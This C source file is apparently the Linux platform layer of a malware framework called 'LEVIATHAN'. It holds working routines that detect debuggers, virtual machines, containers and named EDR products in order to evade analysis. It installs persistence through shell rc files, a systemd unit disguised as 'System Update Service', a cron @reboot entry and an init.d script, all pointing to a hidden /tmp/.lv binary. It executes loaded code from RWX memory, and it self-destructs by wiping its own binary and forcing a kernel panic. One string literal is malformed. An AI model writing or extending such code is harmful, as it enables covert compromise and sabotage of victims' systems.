/*
 * LEVIATHAN — PAL LINUX IMPLEMENTATION
 *
 * POSIX-based implementation for Linux and Android (NDK subset).
 * Uses: pthread, mmap, /proc, ptrace, getrandom, epoll
 */

#include "../include/pal.h"

#ifdef PAL_OS_LINUX

#include <pthread.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <unistd.h>
#include <signal.h>
#include <time.h>
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <netdb.h>
#include <sys/syscall.h>
#include <errno.h>

/* ═══════ Memory ═══════ */

void* pal_alloc(u32 size) {
    return malloc(size);
}

void pal_free(void *ptr) {
    free(ptr);
}

void* pal_alloc_exec(u32 size) {
    return mmap(NULL, size, PROT_READ | PROT_WRITE | PROT_EXEC,
                MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
}

int pal_protect(void *addr, u32 size, PALProt prot) {
    int p = 0;
    if (prot & PAL_PROT_READ)  p |= PROT_READ;
    if (prot & PAL_PROT_WRITE) p |= PROT_WRITE;
    if (prot & PAL_PROT_EXEC)   p |= PROT_EXEC;
    return mprotect(addr, size, p);
}

void pal_zero(void *ptr, u32 size) {
    memset(ptr, 0, size);
}

/* ═══════ Threads ═══════ */

int pal_thread_create(pal_thread_fn fn) {
    pthread_t tid;
    return pthread_create(&tid, NULL, (void*(*)(void*))fn, NULL) == 0 ? 1 : 0;
}

void pal_sleep(u32 ms) {
    usleep(ms * 1000);
}

u64 pal_get_tick_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (u64)ts.tv_sec * 1000ULL + (u64)ts.tv_nsec / 1000000ULL;
}

/* ═══════ Process ═══════ */

u32 pal_get_pid(void) { return (u32)getpid(); }

int pal_process_kill(u32 pid) { return kill((pid_t)pid, SIGKILL) == 0 ? 1 : 0; }

int pal_is_debugged(void) {
    /* Check /proc/self/status for TracerPid */
    char buf[256];
    int fd = open("/proc/self/status", O_RDONLY);
    if (fd < 0) return 0;
    int n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0) return 0;
    buf[n] = 0;
    char *p = strstr(buf, "TracerPid:");
    if (!p) return 0;
    p += 10;
    while (*p == ' ' || *p == '\t') p++;
    return atoi(p) != 0;
}

int pal_is_vm(void) {
    /* Check DMI info for VM signatures */
    const char *vm_files[] = {
        "/sys/class/dmi/id/product_name",
        "/sys/class/dmi/id/sys_vendor",
        "/proc/cpuinfo"
    };
    const char *vm_sigs[] = {
        "VMware", "VirtualBox", "QEMU", "KVM", "Xen",
        "Hyper-V", "Parallels", "Bochs", NULL
    };
    for (int i = 0; i < 3; i++) {
        FILE *f = fopen(vm_files[i], "r");
        if (!f) continue;
        char buf[256];
        while (fgets(buf, sizeof(buf), f)) {
            for (int j = 0; vm_sigs[j]; j++) {
                if (strstr(buf, vm_sigs[j])) {
                    fclose(f);
                    return 1;
                }
            }
        }
        fclose(f);
    }
    return 0;
}

int pal_is_sandbox(void) {
    /* Check for common sandbox artifacts */
    if (access("/proc/self/cgroup", F_OK) == 0) {
        FILE *f = fopen("/proc/self/cgroup", "r");
        if (f) {
            char buf[256];
            while (fgets(buf, sizeof(buf), f)) {
                if (strstr(buf, "docker") || strstr(buf, "lxc") ||
                    strstr(buf, "kubepods")) {
                    fclose(f);
                    return 1;
                }
            }
            fclose(f);
        }
    }
    return 0;
}

int pal_is_hypervisor(void) {
    /* Check /proc/cpuinfo for hypervisor flag */
    FILE *f = fopen("/proc/cpuinfo", "r");
    if (!f) return 0;
    char buf[1024];
    while (fgets(buf, sizeof(buf), f)) {
        if (strstr(buf, "hypervisor")) {
            fclose(f);
            return 1;
        }
    }
    fclose(f);
    return 0;
}

int pal_is_edr_present(void) {
    /* Check for common Linux EDR processes */
    const char *edr_procs[] = {
        "/opt/falcon*, "/opt/crowdstrike", "/opt/sentinelone",
        "/usr/local/bin/osqueryd", "/opt/elastic", NULL
    };
    for (int i = 0; edr_procs[i]; i++) {
        if (access(edr_procs[i], F_OK) == 0) return 1;
    }
    return 0;
}

float pal_compute_threat_level(void) {
    float t = 0.0f;
    t += pal_is_debugged() ? 0.3f : 0.0f;
    t += pal_is_vm() ? 0.2f : 0.0f;
    t += pal_is_sandbox() ? 0.2f : 0.0f;
    t += pal_is_hypervisor() ? 0.1f : 0.0f;
    return t;
}

/* ═══════ Filesystem ═══════ */

int pal_file_write(const char *path, const u8 *data, u32 len) {
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return 0;
    u32 written = 0;
    while (written < len) {
        ssize_t n = write(fd, data + written, len - written);
        if (n <= 0) { close(fd); return 0; }
        written += n;
    }
    close(fd);
    return 1;
}

int pal_file_read(const char *path, u8 *buf, u32 max) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return 0;
    ssize_t n = read(fd, buf, max);
    close(fd);
    return n > 0 ? (int)n : 0;
}

int pal_file_delete(const char *path) {
    return unlink(path) == 0 ? 1 : 0;
}

int pal_file_exists(const char *path) {
    return access(path, F_OK) == 0 ? 1 : 0;
}

int pal_file_append(const char *path, const u8 *data, u32 len) {
    int fd = open(path, O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (fd < 0) return 0;
    ssize_t n = write(fd, data, len);
    close(fd);
    return n > 0 ? 1 : 0;
}

/* ═══════ Network ═══════ */

void pal_net_init(void) {
    /* Linux doesn't need WSAStartup */
}

int pal_tcp_connect(const char *host, u16 port) {
    struct addrinfo hints = {0}, *res;
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;

    char port_str[8];
    snprintf(port_str, sizeof(port_str), "%u", port);

    if (getaddrinfo(host, port_str, &hints, &res) != 0) return -1;

    int sock = socket(res->ai_family, res->ai_socktype, res->ai_protocol);
    if (sock < 0) { freeaddrinfo(res); return -1; }

    if (connect(sock, res->ai_addr, res->ai_addrlen) < 0) {
        close(sock);
        freeaddrinfo(res);
        return -1;
    }

    freeaddrinfo(res);
    return sock;
}

int pal_send(int sock, const u8 *data, u32 len) {
    return (int)send(sock, data, len, 0);
}

int pal_recv(int sock, u8 *buf, u32 max) {
    return (int)recv(sock, buf, max, 0);
}

void pal_close(int sock) {
    close(sock);
}

int pal_udp_send(const char *host, u16 port, const u8 *data, u32 len) {
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) return 0;

    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(port);
    inet_pton(AF_INET, host, &addr.sin_addr);

    int ret = sendto(sock, data, len, 0, (struct sockaddr*)&addr, sizeof(addr));
    close(sock);
    return ret > 0 ? 1 : 0;
}

/* ═══════ Entropy ═══════ */

u64 pal_rdtsc(void) {
#if defined(__x86_64__)
    unsigned int lo, hi;
    __asm__ __volatile__("rdtsc" : "=a"(lo), "=d"(hi));
    return ((u64)hi << 32) | lo;
#elif defined(__aarch64__)
    u64 val;
    __asm__ __volatile__("mrs %0, cntvct_el0" : "=r"(val));
    return val;
#else
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (u64)ts.tv_sec * 1000000000ULL + ts.tv_nsec;
#endif
}

int pal_rdrand(u64 *out) {
#if defined(__x86_64__)
    int ok;
    __asm__ __volatile__("rdrand %0; setc %1" : "=r"(*out), "=r"(ok) : : "cc");
    return ok;
#else
    *out = pal_rdtsc();
    return 1;
#endif
}

void pal_entropy(u8 *out, u32 len) {
    /* Use /dev/urandom + RDTSC mixing */
    int fd = open("/dev/urandom", O_RDONLY);
    if (fd >= 0) {
        u32 read_bytes = 0;
        while (read_bytes < len) {
            ssize_t n = read(fd, out + read_bytes, len - read_bytes);
            if (n <= 0) break;
            read_bytes += n;
        }
        close(fd);
    }
    /* XOR with RDTSC for extra mixing */
    u64 tsc = pal_rdtsc();
    for (u32 i = 0; i < len; i++) {
        out[i] ^= (u8)(tsc >> (i * 8 % 64));
    }
}

/* ═══════ Persistence ═══════ */

int pal_persist_reg(void) {
    /* Linux: bashrc / profile persistence */
    const char *targets[] = {
        "/.bashrc", "/.profile", "/.bash_profile", "/.zshrc"
    };
    char path[512];
    const char *home = getenv("HOME");
    if (!home) return 0;

    const char *payload = "nohup /tmp/.lv/updater >/dev/null 2>&1 &\n";
    int success = 0;
    for (int i = 0; i < 4; i++) {
        snprintf(path, sizeof(path), "%s%s", home, targets[i]);
        if (pal_file_append(path, (const u8*)payload, (u32)strlen(payload))) {
            success = 1;
        }
    }
    return success;
}

int pal_persist_service(void) {
    /* Linux: systemd service */
    const char *service =
        "[Unit]\nDescription=System Update Service\n"
        "[Service]\nType=simple\nExecStart=/tmp/.lv/updater\n"
        "Restart=always\nRestartSec=60\n"
        "[Install]\nWantedBy=multi-user.target\n";

    pal_file_write("/etc/systemd/system/system-update.service",
                   (const u8*)service, (u32)strlen(service));
    system("systemctl daemon-reload 2>/dev/null");
    system("systemctl enable system-update 2>/dev/null");
    system("systemctl start system-update 2>/dev/null");
    return 1;
}

int pal_persist_boot(void) {
    /* Linux: crontab + init.d */
    system("(crontab -l 2>/dev/null; echo '@reboot /tmp/.lv/updater') | crontab - 2>/dev/null");
    pal_file_write("/etc/init.d/leviathan",
                   (const u8*)"#!/bin/sh\n/tmp/.lv/updater &\n",
                   27);
    system("chmod +x /etc/init.d/leviathan 2>/dev/null");
    system("update-rc.d leviathan defaults 2>/dev/null");
    return 1;
}

int pal_persist_all(void) {
    int r = 0;
    r |= pal_persist_reg();
    r |= pal_persist_service();
    r |= pal_persist_boot();
    return r;
}

/* ═══════ Self-destruct ═══════ */

void pal_self_destruct(void) {
    /* Wipe own binary from disk */
    char self_path[512];
    ssize_t len = readlink("/proc/self/exe", self_path, sizeof(self_path) - 1);
    if (len > 0) {
        self_path[len] = 0;
        /* Overwrite with zeros */
        int fd = open(self_path, O_WRONLY);
        if (fd >= 0) {
            struct stat st;
            if (fstat(fd, &st) == 0) {
                u8 *zeros = (u8*)calloc(1, st.st_size);
                if (zeros) {
                    write(fd, zeros, st.st_size);
                    free(zeros);
                }
            }
            close(fd);
        }
        unlink(self_path);
    }

    /* Kill all our child processes */
    system("pkill -f .lv 2>/dev/null");

    /* Kernel panic via /proc/sysrq-trigger */
    int fd = open("/proc/sysrq-trigger", O_WRONLY);
    if (fd >= 0) {
        write(fd, "c", 1);  /* SysRq crash */
        close(fd);
    }

    /* Exit */
    _exit(0xDEAD);
}

/* ═══════ OS Identification ═══════ */

PALOSType pal_get_os(void) {
    return PAL_OS_LINUX_E;
}

const char* pal_get_os_name(void) {
    return "Linux";
}

/* ═══════ Module Loading ═══════ */

pal_module_entry pal_module_load(const u8 *code, u32 size) {
    void *mem = pal_alloc_exec(size);
    if (!mem) return NULL;
    memcpy(mem, code, size);
    return (pal_module_entry)mem;
}

#endif /* PAL_OS_LINUX */
